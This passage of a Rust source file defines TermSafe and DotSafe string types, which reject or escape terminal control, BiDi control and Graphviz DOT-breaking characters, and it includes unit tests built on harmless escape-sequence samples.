impl<'a> PartialEq<Cow<'a, str>> for TermSafe {
    fn eq(&self, other: &Cow<'a, str>) -> bool {
        self.0 == **other
    }
}

impl<'a> PartialEq<TermSafe> for Cow<'a, str> {
    fn eq(&self, other: &TermSafe) -> bool {
        **self == other.0
    }
}

impl Serialize for TermSafe {
    fn serialize<S>(&self, serializer: S) -> Result<S::Ok, S::Error>
    where
        S: Serializer,
    {
        self.0.serialize(serializer)
    }
}

impl<'de> Deserialize<'de> for TermSafe {
    fn deserialize<D>(deserializer: D) -> Result<Self, D::Error>
    where
        D: Deserializer<'de>,
    {
        struct TermSafeVisitor;

        impl<'de> serde::de::Visitor<'de> for TermSafeVisitor {
            type Value = TermSafe;

            fn expecting(&self, formatter: &mut Formatter<'_>) -> fmt::Result {
                formatter.write_str("a string without terminal control or BiDi control characters")
            }

            fn visit_str<E>(self, v: &str) -> Result<Self::Value, E>
            where
                E: serde::de::Error,
            {
                TermSafe::try_from(v).map_err(E::custom)
            }

            fn visit_string<E>(self, v: String) -> Result<Self::Value, E>
            where
                E: serde::de::Error,
            {
                TermSafe::try_from(v).map_err(E::custom)
            }
        }

        deserializer.deserialize_string(TermSafeVisitor)
    }
}

/// Returns `true` if `c` is unsafe inside a Graphviz DOT string literal.
///
/// Unsafe characters include:
/// - Double quotes (`"`) which can break out of string literals.
/// - Backslashes (`\`) which serve as escape prefixes.
/// - ASCII and Unicode control characters (C0, C1, DEL).
#[inline]
pub const fn is_dot_unsafe_character(c: char) -> bool {
    c == '"' || c == '\\' || is_control_character(c)
}

/// Returns `true` if `s` contains any characters unsafe for Graphviz DOT format.
#[inline]
pub fn contains_dot_unsafe_characters(s: &str) -> bool {
    s.chars().any(is_dot_unsafe_character)
}

/// An error indicating that an unsafe DOT character was found in a string when constructing
/// a [`DotSafe`].
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct DotCharError {
    /// The byte index in the string where the first unsafe character was encountered.
    pub byte_index: usize,
    /// The unsafe character that was encountered.
    pub character: char,
}

impl DotCharError {
    /// Returns the byte index where the unsafe character occurred.
    pub fn byte_index(&self) -> usize {
        self.byte_index
    }

    /// Returns the unsafe character that caused the failure.
    pub fn character(&self) -> char {
        self.character
    }
}

impl Display for DotCharError {
    fn fmt(&self, f: &mut Formatter<'_>) -> fmt::Result {
        write!(
            f,
            "string contains unsafe DOT character {:?} (U+{:04X}) at byte index {}",
            self.character, self.character as u32, self.byte_index
        )
    }
}

impl Error for DotCharError {}

/// A safe string type that prevents Graphviz DOT injection attacks.
///
/// Graphviz DOT syntax interprets double quotes (`"`) as string boundaries and backslashes
/// (`\`) as escape characters. Control characters can corrupt graph parsers or trigger
/// terminal escape sequence execution.
///
/// When untrusted identifiers (such as node monikers, driver URLs, device names, or service
/// offer names) are emitted into DOT files, unescaped characters could allow an attacker
/// to break out of attributes or inject arbitrary graph nodes, edges, or styling.
#[derive(Clone, Default, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub struct DotSafe(String);

impl DotSafe {
    /// Constructs a `DotSafe` by escaping backslashes (`\` -> `\\`), double quotes (`"` -> `\"`),
    /// newlines (`\n` and `\r\n` -> `\n`), and replacing any remaining control characters with
    /// ([`char::REPLACEMENT_CHARACTER`] / `\u{FFFD}`).
    pub fn from_str_lossy(s: impl AsRef<str>) -> Self {
        let input = s.as_ref();
        let mut escaped = String::with_capacity(input.len());
        let mut chars = input.chars().peekable();
        while let Some(c) = chars.next() {
            match c {
                '\\' => escaped.push_str("\\\\"),
                '"' => escaped.push_str("\\\""),
                '\n' => escaped.push_str("\\n"),
                '\r' => {
                    if chars.peek() == Some(&'\n') {
                        chars.next();
                        escaped.push_str("\\n");
                    } else {
                        escaped.push(char::REPLACEMENT_CHARACTER);
                    }
                }
                c if is_control_character(c) => escaped.push(char::REPLACEMENT_CHARACTER),
                c => escaped.push(c),
            }
        }
        Self(escaped)
    }

    /// Returns a slice referencing the contained string.
    pub fn as_str(&self) -> &str {
        &self.0
    }

    /// Returns the contained string.
    pub fn into_inner(self) -> String {
        self.0
    }
}

impl Deref for DotSafe {
    type Target = str;

    fn deref(&self) -> &Self::Target {
        &self.0
    }
}

impl AsRef<str> for DotSafe {
    fn as_ref(&self) -> &str {
        &self.0
    }
}

impl Borrow<str> for DotSafe {
    fn borrow(&self) -> &str {
        &self.0
    }
}

impl Display for DotSafe {
    fn fmt(&self, f: &mut Formatter<'_>) -> fmt::Result {
        Display::fmt(&self.0, f)
    }
}

impl Debug for DotSafe {
    fn fmt(&self, f: &mut Formatter<'_>) -> fmt::Result {
        f.debug_tuple("DotSafe").field(&self.0).finish()
    }
}

impl From<DotSafe> for String {
    fn from(safe_string: DotSafe) -> Self {
        safe_string.0
    }
}

impl TryFrom<&str> for DotSafe {
    type Error = DotCharError;

    fn try_from(s: &str) -> Result<Self, Self::Error> {
        if let Some((byte_index, character)) =
            s.char_indices().find(|(_, c)| is_dot_unsafe_character(*c))
        {
            Err(DotCharError { byte_index, character })
        } else {
            Ok(Self(s.to_owned()))
        }
    }
}

impl TryFrom<String> for DotSafe {
    type Error = DotCharError;

    fn try_from(s: String) -> Result<Self, Self::Error> {
        Self::try_from(s.as_str())
    }
}

impl FromStr for DotSafe {
    type Err = DotCharError;

    fn from_str(s: &str) -> Result<Self, Self::Err> {
        Self::try_from(s)
    }
}

impl PartialEq<str> for DotSafe {
    fn eq(&self, other: &str) -> bool {
        self.0 == other
    }
}

impl PartialEq<&str> for DotSafe {
    fn eq(&self, other: &&str) -> bool {
        self.0 == *other
    }
}

impl PartialEq<String> for DotSafe {
    fn eq(&self, other: &String) -> bool {
        &self.0 == other
    }
}

impl PartialEq<&String> for DotSafe {
    fn eq(&self, other: &&String) -> bool {
        &self.0 == *other
    }
}

impl PartialEq<DotSafe> for str {
    fn eq(&self, other: &DotSafe) -> bool {
        self == &other.0
    }
}

impl PartialEq<DotSafe> for &str {
    fn eq(&self, other: &DotSafe) -> bool {
        *self == &other.0
    }
}

impl PartialEq<DotSafe> for String {
    fn eq(&self, other: &DotSafe) -> bool {
        self == &other.0
    }
}

impl PartialEq<DotSafe> for &String {
    fn eq(&self, other: &DotSafe) -> bool {
        *self == &other.0
    }
}

impl Serialize for DotSafe {
    fn serialize<S>(&self, serializer: S) -> Result<S::Ok, S::Error>
    where
        S: Serializer,
    {
        self.0.serialize(serializer)
    }
}

impl<'de> Deserialize<'de> for DotSafe {
    fn deserialize<D>(deserializer: D) -> Result<Self, D::Error>
    where
        D: Deserializer<'de>,
    {
        let s = String::deserialize(deserializer)?;
        DotSafe::try_from(s).map_err(serde::de::Error::custom)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use assert_matches::assert_matches;
    use std::borrow::Borrow;
    use std::cell::Cell;
    use std::collections::{BTreeSet, HashSet};

    #[test]
    fn test_accepts_clean_strings() {
        let safe = TermSafe::try_from("hello-world_123").unwrap();
        assert_eq!(safe.as_str(), "hello-world_123");
        assert_eq!(safe.len(), 15);
        assert!(!safe.is_empty());
        assert_eq!(safe, "hello-world_123");

        let empty = TermSafe::try_from("").unwrap();
        assert_eq!(empty.as_str(), "");
        assert_eq!(empty.len(), 0);
        assert!(empty.is_empty());

        let unicode = TermSafe::try_from("こんにちは 🚀 世界").unwrap();
        assert_eq!(unicode.as_str(), "こんにちは 🚀 世界");
    }

    #[test]
    fn test_rejects_ascii_control_characters() {
        // ESC (\x1b)
        assert_matches!(
            TermSafe::try_from("hello\x1b[31mworld"),
            Err(ControlCharError { byte_index: 5, character: '\x1b' })
        );

        // NUL (\x00)
        assert_matches!(
            TermSafe::try_from("\x00prefix"),
            Err(ControlCharError { byte_index: 0, character: '\0' })
        );

        // BEL (\x07)
        assert_matches!(
            TermSafe::try_from("alert\x07"),
            Err(ControlCharError { byte_index: 5, character: '\x07' })
        );

        // BS (\x08)
        assert_matches!(
            TermSafe::try_from("back\x08space"),
            Err(ControlCharError { byte_index: 4, character: '\x08' })
        );

        // TAB (\t / \x09)
        assert_matches!(
            TermSafe::try_from("tab\tseparated"),
            Err(ControlCharError { byte_index: 3, character: '\t' })
        );

        // LF (\n / \x0a)
        assert_matches!(
            TermSafe::try_from("line1\nline2"),
            Err(ControlCharError { byte_index: 5, character: '\n' })
        );

        // CR (\r / \x0d)
        assert_matches!(
            TermSafe::try_from("line1\rline2"),
            Err(ControlCharError { byte_index: 5, character: '\r' })
        );

        // DEL (\x7f)
        assert_matches!(
            TermSafe::try_from("delete\x7fchar"),
            Err(ControlCharError { byte_index: 6, character: '\x7f' })
        );
    }

    #[test]
    fn test_rejects_c1_control_characters() {
        // C1 CSI (\u{009B})
        assert_matches!(
            TermSafe::try_from("c1_\u{009b}_control"),
            Err(ControlCharError { byte_index: 3, character: '\u{009B}' })
        );

        // C1 OSC (\u{009D})
        assert_matches!(
            TermSafe::try_from("c1_\u{009d}_osc"),
            Err(ControlCharError { byte_index: 3, character: '\u{009D}' })
        );

        // C1 boundary U+0080
        assert_matches!(
            TermSafe::try_from("c1_\u{0080}"),
            Err(ControlCharError { byte_index: 3, character: '\u{0080}' })
        );

        // C1 boundary U+009F
        assert_matches!(
            TermSafe::try_from("c1_\u{009f}"),
            Err(ControlCharError { byte_index: 3, character: '\u{009F}' })
        );
    }

    #[test]
    fn test_multi_byte_utf8_error_index() {
        // "こんにちは" is 15 bytes (3 bytes per character)
        let s = "こんにちは\x1b[31m";
        let err = TermSafe::try_from(s).unwrap_err();
        assert_eq!(err.byte_index(), 15);
        assert_eq!(err.character(), '\x1b');
    }

    #[test]
    fn test_from_str_lossy() {
        let s = "hello\x1b[31mworld\x07!";
        let safe = TermSafe::from_str_lossy(s);
        assert_eq!(
            safe.as_str(),
            &format!(
                "hello{}[31mworld{}!",
                char::REPLACEMENT_CHARACTER,
                char::REPLACEMENT_CHARACTER
            )
        );

        // String without control characters is unmodified
        let clean = "clean_string";
        assert_eq!(TermSafe::from_str_lossy(clean).as_str(), clean);
    }

    #[test]
    fn test_conversions_and_traits() {
        let safe = TermSafe::try_from("test string").unwrap();

        // Display
        assert_eq!(format!("{safe}"), "test string");

        // Debug
        assert_eq!(format!("{safe:?}"), "TermSafe(\"test string\")");

        // Deref
        assert!(safe.starts_with("test"));
        assert!(safe.ends_with("string"));
        assert_eq!(&safe[0..4], "test");

        // AsRef
        let s_ref: &str = safe.as_ref();
        assert_eq!(s_ref, "test string");

        // Borrow
        let borrowed: &str = safe.borrow();
        assert_eq!(borrowed, "test string");

        // From / Into String
        let owned: String = safe.clone().into();
        assert_eq!(owned, "test string");
        assert_eq!(safe.clone().into_inner(), "test string");

        // FromStr
        let parsed = "parsed_str".parse::<TermSafe>().unwrap();
        assert_eq!(parsed, "parsed_str");
        assert!("bad\nstr".parse::<TermSafe>().is_err());

        // TryFrom
        assert_eq!(TermSafe::try_from("good").unwrap(), "good");
        assert!(TermSafe::try_from("bad\0").is_err());
        assert_eq!(TermSafe::try_from(String::from("good_owned")).unwrap(), "good_owned");
        assert!(TermSafe::try_from(String::from("bad\x1b_owned")).is_err());

        // PartialEq comparisons
        let s = TermSafe::try_from("abc").unwrap();
        assert_eq!(s, "abc");
        assert_eq!("abc", s);
        assert_eq!(s, *"abc");
        assert_eq!(*"abc", s);
        assert_eq!(s, String::from("abc"));
        assert_eq!(String::from("abc"), s);

        // Default
        let default_safe = TermSafe::default();
        assert_eq!(default_safe, "");

        // Path and OsStr
        let path: &Path = safe.as_ref();
        assert_eq!(path, Path::new("test string"));
        let os_str: &OsStr = safe.as_ref();
        assert_eq!(os_str, OsStr::new("test string"));
        let bytes: &[u8] = safe.as_ref();
        assert_eq!(bytes, b"test string");
        let path_buf: PathBuf = safe.clone().into();
        assert_eq!(path_buf, PathBuf::from("test string"));

        // Cow
        let cow_owned: Cow<'_, str> = safe.clone().into();
        assert_eq!(cow_owned, Cow::Borrowed("test string"));
        let cow_borrowed: Cow<'_, str> = (&safe).into();
        assert_eq!(cow_borrowed, Cow::Borrowed("test string"));
        assert_eq!(safe, Cow::Borrowed("test string"));
        assert_eq!(Cow::Borrowed("test string"), safe);
    }

    #[test]
    fn test_from_str_escaped() {
        let s = "hello\x1b[31mworld\x07!\r\n";
        let safe = TermSafe::from_str_escaped(s);
        assert_eq!(safe.as_str(), "hello\\u{1b}[31mworld\\u{7}!\\r\\n");

        // String without control characters is unmodified
        let clean = "clean_string";
        assert_eq!(TermSafe::from_str_escaped(clean).as_str(), clean);
    }

    #[test]
    fn test_error_display() {
        let err = TermSafe::try_from("foo\x1bbar").unwrap_err();
        let display_msg = format!("{err}");
        assert!(display_msg.contains("byte index 3"));
        assert!(display_msg.contains("U+001B"));
    }

    #[test]
    fn test_serde_json() {
        let safe = TermSafe::try_from("serde_test").unwrap();
        let json = serde_json::to_string(&safe).unwrap();
        assert_eq!(json, "\"serde_test\"");

        let deserialized: TermSafe = serde_json::from_str(&json).unwrap();
        assert_eq!(deserialized, safe);

        // Deserializing control characters should fail
        let bad_json = "\"hello\\u001bworld\"";
        let res: Result<TermSafe, _> = serde_json::from_str(bad_json);
        assert!(res.is_err());
    }

    #[test]
    fn test_is_control_and_contains_control() {
        assert!(is_control_character('\x1b'));
        assert!(is_control_character('\0'));
        assert!(is_control_character('\n'));
        assert!(!is_control_character('a'));
        assert!(!is_control_character(' '));
        assert!(!is_control_character('🦀'));

        assert!(contains_control_characters("hello\nworld"));
        assert!(!contains_control_characters("hello world 🦀"));
    }

    #[test]
    fn test_bidi_control_classification_and_term_safe() {
        const ALL_BIDI_CONTROLS: [char; 12] = [
            '\u{061C}', // ALM
            '\u{200E}', // LRM
            '\u{200F}', // RLM
            '\u{202A}', // LRE
            '\u{202B}', // RLE
            '\u{202C}', // PDF
            '\u{202D}', // LRO
            '\u{202E}', // RLO
            '\u{2066}', // LRI
            '\u{2067}', // RLI
            '\u{2068}', // FSI
            '\u{2069}', // PDI
        ];

        for ch in ALL_BIDI_CONTROLS {
            assert!(is_bidi_control(ch), "expected {ch:?} to be BiDi control");
            assert!(is_term_unsafe_character(ch), "expected {ch:?} to be term-unsafe");
            assert!(!is_control_character(ch), "is_control_character should remain c.is_control()");

            let input = format!("pre{ch}post");
            assert!(contains_term_unsafe_characters(&input));
            let err = TermSafe::try_from(input.as_str()).unwrap_err();
            assert_eq!(err, ControlCharError { byte_index: 3, character: ch });
            assert_eq!(
                err.to_string(),
                format!(
                    "string contains bidirectional control character {:?} (U+{:04X}) at byte index 3",
                    ch, ch as u32
                )
            );
            assert_eq!(
                TermSafe::from_str_escaped(&input).as_str(),
                format!("pre{}post", ch.escape_default())
            );
            assert_eq!(
                TermSafe::from_str_lossy(&input).as_str(),
                format!("pre{}post", char::REPLACEMENT_CHARACTER)
            );
            assert_eq!(
                DebugEscaped::new(&input).to_string(),
                format!("\"pre{}post\"", ch.escape_default())
            );
        }

        // ControlCharError::Display distinguishes control characters from BiDi controls.
        let ctrl_err = TermSafe::try_from("a\x1bb").unwrap_err();
        assert_eq!(
            ctrl_err.to_string(),
            "string contains control character '\\u{1b}' (U+001B) at byte index 1"
        );

        // Leading, trailing, and consecutive multi-byte BiDi characters in from_cow_lossy.
        assert_eq!(
            TermSafe::from_cow_lossy(Cow::Borrowed("\u{202e}\u{2066}mid\u{2069}")).as_str(),
            "\u{FFFD}\u{FFFD}mid\u{FFFD}"
        );

        // Preserve ZWJ emoji sequences and printable RTL/Unicode text.
        for clean in ["👨‍👩‍👧‍👦", "🏴‍☠️", "שלום", "مرحبا", "hello 🦀 日本語"]
        {
            assert!(!contains_term_unsafe_characters(clean), "unexpected unsafe char in {clean:?}");
            assert_eq!(TermSafe::try_from(clean).unwrap(), clean);
            assert_eq!(TermSafe::from_str_escaped(clean), clean);
        }

        // Deserializing BiDi controls (both escaped JSON and raw UTF-8) into TermSafe must fail,
        // and clean strings deserialize via both visit_str and visit_string.
        assert!(serde_json::from_str::<TermSafe>("\"spoof\\u202etxt\"").is_err());
        assert!(serde_json::from_str::<TermSafe>("\"spoof\u{202e}txt\"").is_err());
        assert_eq!(serde_json::from_str::<TermSafe>("\"clean\\u0020ok\"").unwrap(), "clean ok");
        assert_eq!(serde_json::from_str::<TermSafe>("\"clean\"").unwrap(), "clean");
    }

    #[test]
    fn test_term_safe_allocation_reuse_and_conversions() {
        let original = String::from("clean_string_without_controls");
        let ptr_before = original.as_ptr();
        let safe = TermSafe::try_from(original).unwrap();
        assert_eq!(safe.as_ptr(), ptr_before);

        let borrowed_cow = Cow::Borrowed("clean_borrowed");
        assert_eq!(TermSafe::try_from(borrowed_cow).unwrap(), "clean_borrowed");

        let owned_cow_str = String::from("clean_owned_cow");
        let ptr_cow = owned_cow_str.as_ptr();
        let safe_cow = TermSafe::try_from(Cow::Owned(owned_cow_str)).unwrap();
        assert_eq!(safe_cow.as_ptr(), ptr_cow);

        assert!(TermSafe::try_from(Cow::Borrowed("bad\x1bstring")).is_err());
        assert!(TermSafe::try_from(Cow::Borrowed("bad\u{202e}string")).is_err());

        let original_lossy = String::from("clean_lossy");
        let ptr_lossy = original_lossy.as_ptr();
        let safe_lossy = TermSafe::from_cow_lossy(Cow::Owned(original_lossy));
        assert_eq!(safe_lossy.as_ptr(), ptr_lossy);

        let dirty_lossy = TermSafe::from_cow_lossy(Cow::Owned(String::from("a\x1b\u{202e}b")));
        assert_eq!(dirty_lossy.as_str(), "a\u{FFFD}\u{FFFD}b");

        let original_escaped = String::from("clean_escaped");
        let ptr_escaped = original_escaped.as_ptr();
        let safe_escaped = TermSafe::from_cow_escaped(Cow::Owned(original_escaped));
        assert_eq!(safe_escaped.as_ptr(), ptr_escaped);

        let dirty_escaped = TermSafe::from_cow_escaped(Cow::Owned(String::from("a\x1b\u{202e}b")));
        assert_eq!(dirty_escaped.as_str(), "a\\u{1b}\\u{202e}b");

        let boxed: Box<str> = "boxed_str".into();
        let safe_box = TermSafe::try_from(boxed).unwrap();
        assert_eq!(safe_box, "boxed_str");
        let boxed_out: Box<str> = safe_box.clone().into();
        assert_eq!(&*boxed_out, "boxed_str");
        let vec_bytes: Vec<u8> = safe_box.into();
        assert_eq!(vec_bytes, b"boxed_str");

        let bad_box: Box<str> = "bad\x1bbox".into();
        assert_matches!(
            TermSafe::try_from(bad_box),
            Err(ControlCharError { byte_index: 3, character: '\x1b' })
        );
        let bad_bidi_box: Box<str> = "bad\u{202e}box".into();
        assert_matches!(
            TermSafe::try_from(bad_bidi_box),
            Err(ControlCharError { byte_index: 3, character: '\u{202e}' })
        );
    }

    #[test]
    fn test_escape_cow() {
        assert_matches!(TermSafe::escape_cow("clean 日本語"), Cow::Borrowed("clean 日本語"));
        let dirty = TermSafe::escape_cow("a\x1b[31mb\u{009b}c\u{202e}d");
        assert_matches!(dirty, Cow::Owned(_));
        assert_eq!(dirty.as_ref(), "a\\u{1b}[31mb\\u{9b}c\\u{202e}d");
    }

    #[test]
    fn test_display_escaped_str() {
        assert_eq!(format!("{}", TermSafe::display_escaped("clean 日本語")), "clean 日本語");
        assert_eq!(
            format!("{}", TermSafe::display_escaped("a\x1b[31m\r\n\x7f\u{009b}\u{202e}b")),
            "a\\u{1b}[31m\\r\\n\\u{7f}\\u{9b}\\u{202e}b"
        );
        // Width, alignment, and precision work identically for clean and escaped inputs.
        assert_eq!(format!("{:>6}", TermSafe::display_escaped("hi")), "    hi");
        assert_eq!(format!("{:>10}", TermSafe::display_escaped("a\nb")), "      a\\nb");
        assert_eq!(format!("{:.4}", TermSafe::display_escaped("a\x1bb")), "a\\u{");
    }

    #[test]
    fn test_display_escaped_bytes() {
        assert_eq!(format!("{}", TermSafe::display_escaped_bytes(b"")), "");
        assert_eq!(format!("{}", TermSafe::display_escaped_bytes(b"hello")), "hello");
        assert_eq!(
            format!("{}", TermSafe::display_escaped_bytes(&[0xff, 0xff])),
            "\u{FFFD}\u{FFFD}"
        );
        // Truncated 4-byte UTF-8 sequence emits a single replacement character.
        assert_eq!(format!("{}", TermSafe::display_escaped_bytes(&[0xf0, 0x9f, 0x98])), "\u{FFFD}");
        assert_eq!(
            format!("{}", TermSafe::display_escaped_bytes(b"a\xff\x1b[31mb\xe2\x80\xaec")),
            "a\u{FFFD}\\u{1b}[31mb\\u{202e}c"
        );
        // Padded formatting for clean UTF-8, dirty UTF-8, and invalid UTF-8 slices.
        assert_eq!(format!("{:>6}", TermSafe::display_escaped_bytes(b"hi")), "    hi");
        assert_eq!(format!("{:>8}", TermSafe::display_escaped_bytes(b"a\nb")), "    a\\nb");
        assert_eq!(format!("{:>6}", TermSafe::display_escaped_bytes(b"a\xffb")), "   a\u{FFFD}b");
    }

    #[test]
    fn test_escaped_display_and_debug_escaped_lazy_wrappers() {
        struct RawDisplay<'a> {
            chunks: &'a [&'a str],
            formatted: &'a Cell<bool>,
        }

        impl Display for RawDisplay<'_> {
            fn fmt(&self, f: &mut Formatter<'_>) -> fmt::Result {
                self.formatted.set(true);
                if f.alternate() {
                    f.write_str("alt:")?;
                }
                for chunk in self.chunks {
                    f.write_str(chunk)?;
                }
                Ok(())
            }
        }

        struct FailingDisplay;
        impl Display for FailingDisplay {
            fn fmt(&self, _f: &mut Formatter<'_>) -> fmt::Result {
                Err(fmt::Error)
            }
        }

        let formatted = Cell::new(false);
        let raw = RawDisplay {
            chunks: &["node\x1b[31m", "\n'q'\"\\", "\x7f\u{009b}\u{202e}日本語"],
            formatted: &formatted,
        };
        let term_wrapper = TermSafe::display_escaped_value(&raw);
        let debug_wrapper = DebugEscaped::new(&raw);
        // Constructing wrappers must not format eagerly.
        assert!(!formatted.get());

        assert_eq!(
            term_wrapper.to_string(),
            "node\\u{1b}[31m\\n'q'\"\\\\u{7f}\\u{9b}\\u{202e}日本語"
        );
        assert!(formatted.get());

        assert_eq!(
            debug_wrapper.to_string(),
            "\"node\\u{1b}[31m\\n'q'\\\"\\\\\\u{7f}\\u{9b}\\u{202e}日本語\""
        );
        // Width, alignment, precision, and alternate flag forwarding.
        let small_flag = Cell::new(false);
        let small = RawDisplay { chunks: &["a", "\nb"], formatted: &small_flag };
        assert_eq!(format!("{:>8}", TermSafe::display_escaped_value(&small)), "    a\\nb");
        assert_eq!(format!("{:.3}", TermSafe::display_escaped_value(&small)), "a\\n");
        assert_eq!(format!("{:#}", TermSafe::display_escaped_value(&small)), "alt:a\\nb");
        assert_eq!(format!("{:>10}", DebugEscaped::new(&small)), "    \"a\\nb\"");
        assert_eq!(format!("{:.4}", DebugEscaped::new(&small)), "\"a\\n");
        assert_eq!(format!("{:#}", DebugEscaped::new(&small)), "\"alt:a\\nb\"");

        // Error propagation through both wrappers (unpadded and padded).
        let mut sink = String::new();
        assert!(write!(sink, "{}", TermSafe::display_escaped_value(FailingDisplay)).is_err());
        assert!(write!(sink, "{:>4}", TermSafe::display_escaped_value(FailingDisplay)).is_err());
        assert!(write!(sink, "{}", DebugEscaped::new(FailingDisplay)).is_err());
        assert!(write!(sink, "{:>4}", DebugEscaped::new(FailingDisplay)).is_err());

        // Debug impls on both wrappers must also stay terminal-safe.
        let term_dbg = format!("{term_wrapper:?}");
        let debug_dbg = format!("{debug_wrapper:?}");
        assert!(!contains_term_unsafe_characters(&term_dbg));
        assert!(!contains_term_unsafe_characters(&debug_dbg));
        assert_eq!(
            debug_dbg,
            "DebugEscaped(\"node\\u{1b}[31m\\n'q'\\\"\\\\\\u{7f}\\u{9b}\\u{202e}日本語\")"
        );
    }

    #[test]
    fn test_escape_multiline_and_separator() {
        assert_matches!(escape_multiline("line1\n\nline2 日本語"), Cow::Borrowed(_));
        assert_eq!(
            escape_multiline("\x1b[31mred\x1b[0m\r\nline2\t\x07\x7f\u{009b}\u{202e}").as_ref(),
            "\\u{1b}[31mred\\u{1b}[0m\\r\nline2\\t\\u{7}\\u{7f}\\u{9b}\\u{202e}"
        );

        assert_matches!(escape_multiline_with_separator("single line", "\n\t"), Cow::Borrowed(_));
        assert_eq!(
            escape_multiline_with_separator("line1\x1b[31m\nline2\r\x07\n\u{2066}l3", "\n\t")
                .as_ref(),
            "line1\\u{1b}[31m\n\tline2\\r\\u{7}\n\t\\u{2066}l3"
        );

        assert_eq!(format!("{}", EscapedMultiline::new("a\x1bb\nc")), "a\\u{1b}b\nc");
        assert_eq!(
            format!("{}", EscapedMultiline::with_separator("a\nb\x07", "\n  ")),
            "a\n  b\\u{7}"
        );
        assert_eq!(format!("{:>6}", EscapedMultiline::new("a\nb")), "   a\nb");
        assert_eq!(format!("{:>10}", EscapedMultiline::new("a\rb\nc")), "    a\\rb\nc");
        assert_eq!(format!("{:.4}", EscapedMultiline::new("a\x1bb\nc")), "a\\u{");
    }

    #[test]
    fn test_escape_json_control_chars_and_display() {
        let clean = "{\n  \"key\": \"日本語 🦀\"\n}";
        assert_matches!(escape_json_control_chars(clean), Cow::Borrowed(_));
        assert_eq!(format!("{}", EscapedJson::new(clean)), clean);

        let value = serde_json::json!({
            "val": "a\x1bb\x7fc\u{009b}d\u{202e}e\u{2066}f",
            "key\x7f\u{0080}\u{009f}\u{061c}": "\\\x7f",
        });
        let pretty = serde_json::to_string_pretty(&value).unwrap();
        let escaped = escape_json_control_chars(&pretty);
        assert_matches!(escaped, Cow::Owned(_));
        assert!(
            !escaped.chars().any(|c| !matches!(c, '\t' | '\n') && is_term_unsafe_character(c)),
            "unexpected terminal-unsafe char in escaped JSON: {escaped:?}"
        );
        assert!(escaped.contains(r"\u007f"));
        assert!(escaped.contains(r"\u009b"));
        assert!(escaped.contains(r"\u202e"));
        assert!(escaped.contains(r"\u2066"));
        assert!(escaped.contains(r"\u061c"));
        let reparsed: serde_json::Value =
            serde_json::from_str(&escaped).expect("escaped JSON must remain valid RFC 8259 JSON");
        assert_eq!(reparsed, value);
        assert_eq!(format!("{}", EscapedJson::new(&pretty)), escaped.as_ref());

        // Bare `\r` and `\r\n` outside JSON strings must not survive raw into terminal output,
        // while keeping RFC 8259 JSON valid.
        let bare_cr = "[\"hidden\",\r\"visible\"]\r\n";
        let escaped_cr = escape_json_control_chars(bare_cr);
        assert_eq!(escaped_cr.as_ref(), "[\"hidden\", \"visible\"]\n");
        assert!(!escaped_cr.contains('\r'));
        assert_eq!(
            serde_json::from_str::<serde_json::Value>(&escaped_cr).unwrap(),
            serde_json::json!(["hidden", "visible"])
        );
        assert_eq!(format!("{}", EscapedJson::new(bare_cr)), escaped_cr.as_ref());

        // Hand-crafted JSON containing raw C0 (ESC, CR, LF, TAB) inside strings, including after
        // escaped backslashes/quotes, is escaped to valid RFC 8259 `\uXXXX` sequences.
        let raw_c0 = "{\"x\":\"a\\\"\\\\\x1b\r\n\tb\"}";
        let escaped_c0 = escape_json_control_chars(raw_c0);
        assert_eq!(escaped_c0.as_ref(), "{\"x\":\"a\\\"\\\\\\u001b\\u000d\\u000a\\u0009b\"}");
        assert_eq!(
            serde_json::from_str::<serde_json::Value>(&escaped_c0).unwrap()["x"],
            "a\"\\\x1b\r\n\tb"
        );

        // Width and precision formatting on clean and dirty JSON.
        assert_eq!(format!("{:>6}", EscapedJson::new("{}")), "    {}");
        assert_eq!(format!("{:>12}", EscapedJson::new("{\"a\":\"\x7f\"}")), "{\"a\":\"\\u007f\"}");
        assert_eq!(
            format!("{:>16}", EscapedJson::new("{\"a\":\"\x7f\"}")),
            "  {\"a\":\"\\u007f\"}"
        );
        assert_eq!(format!("{:.8}", EscapedJson::new("{\"a\":\"\x7f\"}")), "{\"a\":\"\\u");
    }

    // =========================================================================
    // DotSafe Unit Tests
    // =========================================================================

    #[test]
    fn test_dot_safe_accepts_clean_alphanumeric() {
        let safe = DotSafe::try_from("node_123-service").unwrap();
        assert_eq!(safe.as_str(), "node_123-service");
        assert_eq!(safe.len(), 16);
        assert!(!safe.is_empty());
        assert_eq!(safe, "node_123-service");
    }

    #[test]
    fn test_dot_safe_accepts_allowed_punctuation() {
        let punctuation = ".-_/:@~+=?!&()[]{}<>;,*^%$#|'";
        let safe = DotSafe::try_from(punctuation).unwrap();
        assert_eq!(safe.as_str(), punctuation);
    }

    #[test]
    fn test_dot_safe_accepts_empty_and_spaces() {
        let empty = DotSafe::try_from("").unwrap();
        assert_eq!(empty.as_str(), "");
        assert_eq!(empty.len(), 0);
        assert!(empty.is_empty());

        let spaces = DotSafe::try_from("   hello world   ").unwrap();
        assert_eq!(spaces.as_str(), "   hello world   ");
    }

    #[test]
    fn test_dot_safe_accepts_multibyte_unicode() {
        let unicode_samples = [
            "こんにちは 🚀 世界",
            "你好 驱动节点",
            "Geräteüberwachung üöäß",
            "Café résumé",
            "∀x ∈ ℝ : x² ≥ 0",
            "שלום עולם",
            "مرحبا بالعالم",
            "🦀✨🔒",
        ];

        for sample in unicode_samples {
            let safe = DotSafe::try_from(sample).unwrap();
            assert_eq!(safe.as_str(), sample);
        }
    }

    #[test]
    fn test_dot_safe_from_str_lossy_double_quotes() {
        assert_eq!(DotSafe::from_str_lossy("foo").as_str(), "foo");
        assert_eq!(DotSafe::from_str_lossy(r#""foo""#).as_str(), r#"\"foo\""#);
        assert_eq!(DotSafe::from_str_lossy(r#""""#).as_str(), r#"\"\""#);
        assert_eq!(DotSafe::from_str_lossy(r#"a"b"c"#).as_str(), r#"a\"b\"c"#);
        assert_eq!(DotSafe::from_str_lossy("\"\"\"\"").as_str(), r#"\"\"\"\""#);
    }

    #[test]
    fn test_dot_safe_from_str_lossy_backslashes() {
        assert_eq!(DotSafe::from_str_lossy(r#"\path\to"#).as_str(), r#"\\path\\to"#);
        assert_eq!(DotSafe::from_str_lossy(r#"foo\"#).as_str(), r#"foo\\"#);
        assert_eq!(DotSafe::from_str_lossy(r#"\foo"#).as_str(), r#"\\foo"#);
        assert_eq!(DotSafe::from_str_lossy(r#"foo\\bar"#).as_str(), r#"foo\\\\bar"#);
    }

    #[test]
